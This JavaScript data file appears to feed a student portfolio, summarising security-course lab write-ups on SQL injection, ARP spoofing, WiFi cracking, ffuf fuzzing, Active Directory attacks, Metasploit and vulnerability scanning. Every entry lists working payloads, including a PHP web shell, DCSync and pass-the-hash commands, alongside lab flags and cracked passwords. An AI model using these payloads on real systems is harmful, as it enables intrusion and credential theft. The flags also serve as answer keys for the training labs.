const writeupsData = [
  {
    id: "sql-injection-fundamentals",
    title: "SQL Injection Fundamentals",
    platform: "Hack The Box",
    category: "Web Exploitation",
    date: "2026-11-12",
    assignment: "Week 8, Assignment 1",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/33",
    summary:
      "Comprehensive walkthrough covering relational database interaction, authentication bypasses via query logic subversion and comment truncation, UNION-based enumeration via INFORMATION_SCHEMA, file reading with LOAD_FILE(), and remote code execution by deploying a PHP web shell via INTO OUTFILE.",
    tools: ["MySQL / MariaDB", "Burp Suite", "OpenVPN", "cURL", "Linux CLI"],
    techniques: [
      "Authentication Bypass (OR & Comment Truncation)",
      "UNION-Based SQL Injection",
      "INFORMATION_SCHEMA Enumeration",
      "Arbitrary File Read (LOAD_FILE)",
      "Remote Code Execution (INTO OUTFILE Web Shell)",
    ],
    keyFindings: [
      {
        task: "Subverting Query Logic",
        objective: "Log in as user 'tom' to retrieve the flag.",
        payload: `" OR username='tom' #`,
        result: "202a1d1a8b195d5e9a57e434cc16000c",
      },
      {
        task: "Using Comments",
        objective: "Log in as the user with ID 5 to retrieve the flag.",
        payload: `x') OR id=5 -- `,
        result: "cdad9ecdf6f14b45ff5c4de32909caec",
      },
      {
        task: "Database Enumeration",
        objective: "Extract password hash for 'newuser' in 'ilfreight.users'.",
        payload: `' UNION SELECT 1, username, password, 4 FROM ilfreight.users WHERE username='newuser' -- -`,
        result: "9da2c9bcdf39d8610954e0e11ea8f45f",
      },
      {
        task: "Reading Files",
        objective: "Read imported PHP config file to obtain database password.",
        payload: `cn' UNION SELECT 1, LOAD_FILE("/var/www/html/config.php"), 3, 4-- -`,
        result: "dB_pAssword_iS_flag!",
      },
      {
        task: "Writing Files",
        objective: "Write a PHP web shell via INTO OUTFILE and retrieve the system flag.",
        payload: `<?php system($_REQUEST[0]); ?>`,
        result: "d2b5b27ae688b6a0f1d21b7d3a0798cd",
      },
      {
        task: "Skills Assessment - chattr GmbH",
        objective: "Extract admin password hash, identify Nginx web root, and achieve RCE.",
        payload: `cn') union select "", '<?php system($_REQUEST[0]); ?>', "", "" into outfile '/var/www/chattr-prod/shell.php'-- -`,
        result: "Web root: /var/www/chattr-prod | Flag: 061b1aeb94dec6bf5d9c27032b3c1d8d",
      },
    ],
    challengesAndResolutions: [
      "HTTPS proxy timeouts in Burp Suite resolved by verifying 127.0.0.1:8080 listener settings and toggling FoxyProxy/intercept states.",
      "Rigid login query constraints bypassed by pivoting to parameter-reflected UNION SELECT injections in the authenticated chat search endpoint (/index.php?q=...).",
      "Column count mismatches isolated using incremental numeric UNION SELECT payloads (1, 2, 3, 4) before querying INFORMATION_SCHEMA.",
    ],
  },
  {
    id: "l2-mac-flooding-arp-spoofing",
    title: "L2 MAC Flooding & ARP Spoofing",
    platform: "TryHackMe",
    category: "Network Security",
    date: "2026-11-03",
    assignment: "Week 9, Assignment 2",
    achievementUrl:
      "https://tryhackme.com/room/layer2?utm_campaign=social_share&utm_medium=social&utm_content=room&utm_source=copy&sharerId=64c3833c7267cf005597bec1",
    summary:
      "Hands-on Data Link Layer exploitation covering dual-homed subnet discovery, passive sniffing limitations on switched networks, switch CAM table exhaustion via MAC flooding, ARP cache poisoning for MITM credential harvesting, and real-time TCP payload modification using custom Ettercap filters.",
    tools: ["Nmap", "tcpdump", "Wireshark", "macof", "Ettercap", "etterfilter", "Netcat", "cURL"],
    techniques: [
      "Layer 2 Network Discovery",
      "Switch CAM Table Exhaustion (MAC Flooding)",
      "ARP Cache Poisoning (MITM)",
      "HTTP Basic Auth Interception",
      "Inline TCP Payload Manipulation (Etterfilter)",
    ],
    keyFindings: [
      {
        task: "MAC Flooding Interception",
        objective: "Overflow switch CAM table to sniff ICMP traffic between Alice and Bob.",
        payload: "macof -i eth1",
        result: "Intercepted 1379-byte ICMP packets (1337-byte data payload) between 192.168.12.1 and 192.168.12.2.",
      },
      {
        task: "MITM Sniffing & Credential Extraction",
        objective: "Poison ARP caches to intercept HTTP Basic Auth credentials and reverse shell traffic.",
        payload: "ettercap -T -i eth1 -M arp",
        result: "Credentials: admin:s3cr3t_P4zz | user.txt Flag: THM{wh0s_$n!ff1ng_0ur_cr3ds}",
      },
      {
        task: "MITM Packet Manipulation",
        objective: "Compile an Ettercap filter to replace 'whoami' in TCP port 4444 traffic with a Go reverse shell.",
        payload: "etterfilter whoami.ecf -o whoami.ef && ettercap -T -i eth1 -M arp /192.168.12.10// /192.168.12.20// -F whoami.ef",
        result: "root.txt Flag: THM{wh4t_an_ev1l_M!tM_u_R}",
      },
    ],
    challengesAndResolutions: [
      "Switch port isolation prevented passive tcpdump sniffing of third-party unicast frames; bypassed using macof CAM flooding and ettercap ARP spoofing.",
      "Target ARP reply validation blocked initial poisoning attempts in Task 6, demonstrating host-level ARP hardening before pivoting to unhardened Ubuntu targets.",
      "Local firewall rules blocked incoming reverse shell callbacks until disabled via ufw disable.",
    ],
  },
  {
    id: "wifi-hacking-101",
    title: "WiFi Hacking 101",
    platform: "TryHackMe",
    category: "Wireless Security",
    date: "2026-11-02",
    assignment: "Week 9, Assignment 1",
    achievementUrl:
      "https://tryhackme.com/room/wifihacking101?utm_campaign=social_share&utm_medium=social&utm_content=room&utm_source=copy&sharerId=64c3833c7267cf005597bec1",
    summary:
      "Foundational WPA/WPA2-Personal security assessment covering wireless monitor mode setup, 4-way handshake capture parameters, HCCAPX conversion for GPU acceleration, and offline dictionary cracking with aircrack-ng.",
    tools: ["airmon-ng", "airodump-ng", "aircrack-ng", "wpaclean", "Hashcat"],
    techniques: [
      "Wireless Monitor Mode Configuration",
      "4-Way Handshake Capture",
      "Offline WPA/WPA2-PSK Dictionary Attack",
      "HCCAPX Format Conversion",
    ],
    keyFindings: [
      {
        task: "Monitor Mode & Packet Capture",
        objective: "Identify commands and flags to capture targeted BSSID handshakes.",
        payload: "airmon-ng check kill && airmon-ng start wlan0",
        result: "Monitor interface: wlan0mon | Capture flags: --bssid, --channel, -w",
      },
      {
        task: "Offline Handshake Cracking",
        objective: "Crack the WPA2-PSK pre-shared key from the captured handshake using rockyou.txt.",
        payload: "aircrack-ng -b 02:1A:11:FF:D9:BD -w /usr/share/wordlists/rockyou.txt capture.cap",
        result: "greeneggsandham",
      },
    ],
    challengesAndResolutions: [
      "Resolved missing rockyou.txt errors by decompressing /usr/share/wordlists/rockyou.txt.gz with gunzip.",
      "Addressed lack of native wireless adapters inside virtualized environments by analyzing hardware passthrough requirements and performing offline capture cracking.",
    ],
  },
  {
    id: "attacking-web-applications-with-ffuf",
    title: "Attacking Web Applications with ffuf",
    platform: "Hack The Box",
    category: "Web Reconnaissance",
    date: "2026-10-26",
    assignment: "Week 7, Assignment 2",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/54",
    summary:
      "Automated web attack-surface enumeration using ffuf, covering directory and recursive scanning, file extension identification, virtual host discovery via Host header injection, and GET/POST parameter and value fuzzing.",
    tools: ["ffuf", "SecLists", "cURL", "Bash"],
    techniques: [
      "Directory & Recursive Fuzzing",
      "File Extension Enumeration",
      "Public Sub-domain & Virtual Host (VHost) Fuzzing",
      "GET & POST Parameter Discovery",
      "Parameter Value Brute-Forcing",
    ],
    keyFindings: [
      {
        task: "Directory & Page Fuzzing",
        objective: "Enumerate hidden directories and PHP pages under /blog.",
        payload: "ffuf -w directory-list-2.3-small.txt:FUZZ -u http://154.57.164.71:42993/blog/FUZZ.php",
        result: "Discovered /forum and /blog/home.php | Flag: HTB{bru73_f0r_c0mm0n_p455w0rd5}",
      },
      {
        task: "Recursive Fuzzing",
        objective: "Traverse subdirectories automatically to locate hidden PHP endpoints.",
        payload: "ffuf -w directory-list-2.3-small.txt:FUZZ -u http://154.57.164.71:42993/FUZZ -recursion -recursion-depth 1 -e .php -v",
        result: "Found /forum/flag.php | Flag: HTB{fuzz1n6_7h3_w3b!}",
      },
      {
        task: "Sub-domain & VHost Fuzzing",
        objective: "Discover hidden subdomains and virtual hosts on inlanefreight.com and academy.htb.",
        payload: "ffuf -w subdomains-top1million-5000.txt:FUZZ -u http://academy.htb:42993/ -H 'Host: FUZZ.academy.htb' -fs 986",
        result: "Subdomain: customer.inlanefreight.com | VHost: test.academy.htb",
      },
      {
        task: "Parameter & Value Fuzzing",
        objective: "Identify accepted GET/POST parameters and brute-force valid ID values.",
        payload: "ffuf -w ids.txt:FUZZ -u http://admin.academy.htb:42993/admin/admin.php -X POST -d 'id=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -fs 768",
        result: "Parameter: user, id=73 | Flag: HTB{p4r4m373r_fuzz1n6_15_k3y!}",
      },
      {
        task: "Skills Assessment - Web Fuzzing",
        objective: "Chain VHost, extension, recursive, and parameter value fuzzing on academy.htb.",
        payload: "ffuf -w names.txt:FUZZ -u http://faculty.academy.htb:43076/courses/linux-security.php7 -X POST -d 'username=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -fs 781",
        result: "VHosts: archive, test, faculty | Extensions: .php, .phps, .php7 | Payload: username=harry | Flag: HTB{w3b_fuzz1n6_m4573r}",
      },
    ],
    challengesAndResolutions: [
      "Eliminated false positives from wordlist license headers by adding the -ic (ignore comments) flag.",
      "Filtered catch-all default HTTP 200 responses by measuring baseline byte counts via curl | wc -c and applying -fs response size filters.",
      "Discovered hidden POST parameters missed by GET scans by switching to -X POST with application/x-www-form-urlencoded headers.",
    ],
  },
  {
    id: "attacktive-directory",
    title: "Attacktive Directory",
    platform: "TryHackMe",
    category: "Active Directory Exploitation",
    date: "2026-10-16",
    assignment: "Week 6, Assignment 2",
    achievementUrl:
      "https://tryhackme.com/room/attacktivedirectory?utm_campaign=social_share&utm_medium=social&utm_content=share-completed-room&utm_source=copy&sharerId=64c3833c7267cf005597bec1",
    summary:
      "End-to-end Active Directory domain compromise from an unauthenticated perspective, chaining Kerberos username enumeration, AS-REP Roasting, SMB share credential extraction, DCSync NTDS.dit dumping, and Pass the Hash administrative access.",
    tools: ["Nmap", "enum4linux", "Kerbrute", "Impacket (GetNPUsers.py, secretsdump.py)", "Hashcat", "smbclient", "Evil-WinRM"],
    techniques: [
      "SMB & NetBIOS Enumeration",
      "Kerberos User Enumeration",
      "AS-REP Roasting (Mode 18200)",
      "SMB Share Enumeration & Base64 Decoding",
      "DCSync Attack (DRSUAPI)",
      "Pass the Hash (PtH)",
    ],
    keyFindings: [
      {
        task: "Kerberos Enumeration & AS-REP Roasting",
        objective: "Enumerate valid domain users and extract/crack AS-REP ticket hashes for accounts without pre-authentication.",
        payload: "GetNPUsers.py spookysec.local/ -usersfile userlist.txt -no-pass -dc-ip 10.49.177.96",
        result: "Cracked svc-admin password: Management2005 | Flag: TryHackMe{K3rb3r0s_Pr3_4uth}",
      },
      {
        task: "SMB Share Inspection",
        objective: "Enumerate accessible SMB shares as svc-admin and extract backup credentials.",
        payload: "smbclient //10.48.167.235/backup -U 'spookysec.local\\svc-admin'",
        result: "Decoded backup_credentials.txt: backup@spookysec.local:backup2517860 | Flag: TryHackMe{B4ckM3UpSc0tty!}",
      },
      {
        task: "DCSync & Pass the Hash",
        objective: "Dump NTDS.dit hashes using backup replication rights and authenticate as Domain Administrator.",
        payload: "secretsdump.py spookysec.local/backup:backup2517860@10.48.167.235 && evil-winrm -i 10.48.167.235 -u Administrator -H 0e0363213e37b94221497260b0bcb4fc",
        result: "Admin NTLM: 0e0363213e37b94221497260b0bcb4fc | Flag: TryHackMe{4ctiveD1rectoryM4st3r}",
      },
    ],
    challengesAndResolutions: [
      "Overcame HTTP 404 wordlist download errors by generating clean user and password lists locally via heredocs.",
      "Clarified Hashcat candidate output by running --show to isolate the cracked password appended to the Kerberos ticket hash.",
      "Bypassed WinRM access restrictions on the low-privilege svc-admin service account by authenticating directly as Domain Administrator via Pass the Hash.",
    ],
  },
  {
    id: "using-the-metasploit-framework",
    title: "Using the Metasploit Framework",
    platform: "Hack The Box",
    category: "Penetration Testing & Exploitation",
    date: "2026-10-16",
    assignment: "Week 6, Assignment 1",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/39",
    summary:
      "End-to-end exploitation and post-exploitation workflows using Metasploit Framework (msfconsole), covering vulnerability matching, staged vs. inline payloads, backgrounded session management, local privilege escalation, and in-memory credential dumping via Meterpreter/Kiwi.",
    tools: ["Metasploit Framework (msfconsole)", "Meterpreter", "Kiwi (Mimikatz)", "Nmap", "cURL", "MSFVenom"],
    techniques: [
      "MS17-010 EternalRomance SMB Exploitation",
      "Web Application RCE (Apache Druid, elFinder, FortiLogger)",
      "Session Backgrounding & Local Privilege Escalation (CVE-2021-3156)",
      "Process Migration (lsass.exe)",
      "In-Memory SAM Hash Dumping (Kiwi)",
    ],
    keyFindings: [
      {
        task: "Modules - EternalRomance",
        objective: "Exploit MS17-010 on Windows Server and retrieve Administrator's flag.txt.",
        payload: "use exploit/windows/smb/ms17_010_psexec (PAYLOAD windows/shell/reverse_tcp)",
        result: "HTB{MSF-W1nD0w5-3xPL01t4t10n}",
      },
      {
        task: "Payloads - Apache Druid RCE",
        objective: "Exploit Apache Druid 0.20.0 on port 8888 to retrieve /root/flag.txt.",
        payload: "use exploit/linux/http/apache_druid_js_rce",
        result: "HTB{MSF_Expl01t4t10n}",
      },
      {
        task: "Sessions & Local Privilege Escalation",
        objective: "Exploit elFinder 2.1.53 as www-data, then escalate to root via Sudo Baron Samedit (CVE-2021-3156).",
        payload: "use exploit/linux/http/elfinder_archive_cmd_injection -> use exploit/linux/local/sudo_baron_samedit",
        result: "Initial user: www-data | Root Flag: HTB{5e55ion5_4r3_sw33t}",
      },
      {
        task: "Meterpreter & Credential Dumping",
        objective: "Exploit FortiLogger 4.4.2.2 as NT AUTHORITY\\SYSTEM, migrate to lsass.exe, and dump SAM hashes.",
        payload: "use exploit/windows/http/fortilogger_arbitrary_fileupload -> migrate 612 -> load kiwi -> lsa_dump_sam",
        result: "htb-student NTLM hash: cf3a5525ee9414229e66279623ed5c58",
      },
    ],
    challengesAndResolutions: [
      "Resolved Meterpreter service timeout on MS17-010 by switching to an un-staged command shell payload (windows/shell/reverse_tcp).",
      "Switched to exploit/linux/http/elfinder_archive_cmd_injection after the exiftran connector check reported the target endpoint was not vulnerable.",
      "Resolved hashdump permission errors by migrating the Meterpreter session into lsass.exe (PID 612) and loading the Kiwi extension to run lsa_dump_sam.",
    ],
  },
  {
    id: "vulnerability-assessment",
    title: "Vulnerability Assessment",
    platform: "Hack The Box",
    category: "Vulnerability Management",
    date: "2026-10-06",
    assignment: "Week 5, Assignment 2",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/108",
    summary:
      "Structured vulnerability management lifecycle covering CVSS v3.1 and DREAD risk scoring, CVE/OVAL standards, scan tuning to avoid production outages, and authenticated assessments using Tenable Nessus and Greenbone OpenVAS.",
    tools: ["Tenable Nessus", "Greenbone OpenVAS (GVM)", "vnstat", "openvasreporting"],
    techniques: [
      "Authenticated Windows & Linux Vulnerability Scanning",
      "CVSS v3.1 & DREAD Risk Prioritization",
      "Plugin ID Filtering & False Positive Management",
      "Scan Performance Throttling & Safe Checks",
    ],
    keyFindings: [
      {
        task: "Nessus Skills Assessment (Windows Server)",
        objective: "Perform authenticated scan on 172.16.16.100 to identify accessible shares and critical/high vulnerabilities.",
        payload: "Authenticated Basic Network Scan (172.16.16.100)",
        result: "Accessible SMB share: wsus | Critical Plugin #156032: Apache Log4j Unsupported Version | High Plugin #26925: VNC Server Unauthenticated Access (Port 5900)",
      },
      {
        task: "OpenVAS Skills Assessment (Linux Server)",
        objective: "Perform authenticated Full and Fast scan on 172.16.16.160 to fingerprint OS and service flaws.",
        payload: "Authenticated Full and Fast Scan (172.16.16.160)",
        result: "OS: Ubuntu 18.04 | Port 21: Anonymous FTP Login Reporting | Port 80: Cleartext Transmission of Sensitive Information via HTTP",
      },
    ],
    challengesAndResolutions: [
      "Used the in-dropdown search inside Nessus filters to quickly locate and isolate findings by exact Plugin ID (e.g., 26925).",
      "Navigated from the high-level OpenVAS report overview into the timestamped scan run to access tabbed Operating Systems, Hosts, and Results views.",
    ],
  },
];

export default writeupsData;